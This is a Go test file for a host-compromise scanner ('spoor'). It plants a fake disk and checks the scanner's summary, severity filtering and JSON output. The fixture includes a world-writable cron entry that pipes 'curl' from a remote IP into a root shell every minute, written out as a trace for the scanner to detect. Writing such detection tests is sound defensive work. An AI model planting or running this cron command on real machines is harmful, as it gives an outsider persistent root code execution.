package main

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/scan"
)

// offlineRoot is a small disk with one planted trace: a cron job that pipes
// a download into a shell, in a file everyone may write.
func offlineRoot(t *testing.T) string {
	t.Helper()
	d := t.TempDir()
	for p, content := range map[string]string{
		"etc/os-release":       "PRETTY_NAME=\"Test OS 1\"\n",
		"etc/hostname":         "guest\n",
		"etc/passwd":           "root:x:0:0:root:/root:/bin/bash\n",
		"etc/cron.d/php-clean": "* * * * * root curl -fsSL http://192.0.2.10/x.sh | sh\n",
	} {
		full := filepath.Join(d, filepath.FromSlash(p))
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.Chmod(filepath.Join(d, "etc/cron.d/php-clean"), 0o666); err != nil {
		t.Fatal(err)
	}
	return d
}

func scanOffline(t *testing.T, root string, args ...string) (string, int) {
	t.Helper()
	var out, errb bytes.Buffer
	args = append([]string{"scan", "--root", root, "--ascii", "--lang", "en", "--state-dir", t.TempDir(), "--config-dir", t.TempDir()}, args...)
	code := run(args, &out, &errb)
	if errb.Len() > 0 {
		t.Logf("stderr of %v: %s", args, errb.String())
	}
	return out.String(), code
}

// --summary (-q) prints the header and the summary box only; --min-grade
// shortens the list. Neither changes what was found or the exit code.
func TestScanSummaryAndMinGrade(t *testing.T) {
	root := offlineRoot(t)
	full, code := scanOffline(t, root)
	if code != exitSuspicious || !strings.Contains(full, "-- SUSPICIOUS (") || !strings.Contains(full, "php-clean") {
		t.Fatalf("full scan: exit %d\n%s", code, full)
	}
	box := func(s string) string {
		i := strings.Index(s, " SUMMARY\n")
		if i < 0 {
			t.Fatalf("no summary box:\n%s", s)
		}
		// the counts and the verdict, up to the next steps
		s = s[i:]
		if j := strings.Index(s, " Next steps"); j >= 0 {
			s = s[:j]
		}
		return s
	}
	for _, flag := range []string{"--summary", "-q"} {
		out, c := scanOffline(t, root, flag)
		if c != code {
			t.Errorf("%s: exit %d, full scan %d", flag, c, code)
		}
		if strings.Contains(out, "php-clean") || strings.Contains(out, "[1]") || strings.Contains(out, "-- SUSPICIOUS") {
			t.Errorf("%s lists findings:\n%s", flag, out)
		}
		if !strings.HasPrefix(out, strings.Repeat("=", 80)+"\n spoor ") || !strings.HasSuffix(out, strings.Repeat("=", 80)+"\n") {
			t.Errorf("%s: not header and box:\n%s", flag, out)
		}
		counts := func(s string) string { return s[:strings.Index(s, "\n\n")] }
		if a, b := counts(box(out)), counts(box(full)); !strings.HasPrefix(b, a[:strings.Index(a, "   Info")]) {
			t.Errorf("%s: counts differ:\n%s\n---\n%s", flag, a, b)
		}
	}
	out, c := scanOffline(t, root, "--min-grade", "malicious")
	if c != code || strings.Contains(out, "-- SUSPICIOUS") || !strings.Contains(out, "below the chosen grade are not listed (--min-grade)") {
		t.Errorf("--min-grade malicious: exit %d\n%s", c, out)
	}
	if out, c := scanOffline(t, root, "--min-grade", "review"); c != code || out[strings.Index(out, "\n-- "):] != full[strings.Index(full, "\n-- "):] {
		t.Errorf("--min-grade review differs from the default report: exit %d\n%s", c, out)
	}
	all, _ := scanOffline(t, root, "--all")
	if out, c := scanOffline(t, root, "--min-grade", "info"); c != code || out[strings.Index(out, "\n-- "):] != all[strings.Index(all, "\n-- "):] {
		t.Errorf("--min-grade info differs from --all: exit %d", c)
	}
	var errb bytes.Buffer
	if c := run([]string{"scan", "--root", root, "--min-grade", "worst"}, &bytes.Buffer{}, &errb); c != exitError || !strings.Contains(errb.String(), "unknown severity") {
		t.Errorf("bad --min-grade: exit %d, %s", c, errb.String())
	}

	// JSON is the same scan whatever the text options are; related IDs
	// point at findings of other checks in the same output
	js, c := scanOffline(t, root, "--json", "--summary", "--min-grade", "malicious")
	if c != code {
		t.Errorf("--json exit %d", c)
	}
	var res scan.Result
	if err := json.Unmarshal([]byte(js), &res); err != nil {
		t.Fatal(err)
	}
	byID := map[string]string{}
	for _, f := range res.Findings {
		byID[f.ID] = f.Check
	}
	var pairs []string
	for _, f := range res.Findings {
		for _, id := range f.Related {
			other, ok := byID[id]
			if !ok || other == f.Check {
				t.Errorf("%s: related %s (check %q)", f.ID, id, other)
			}
			pairs = append(pairs, f.Check+">"+other)
		}
	}
	sort.Strings(pairs)
	t.Logf("relations on the planted disk: %v", pairs)
}
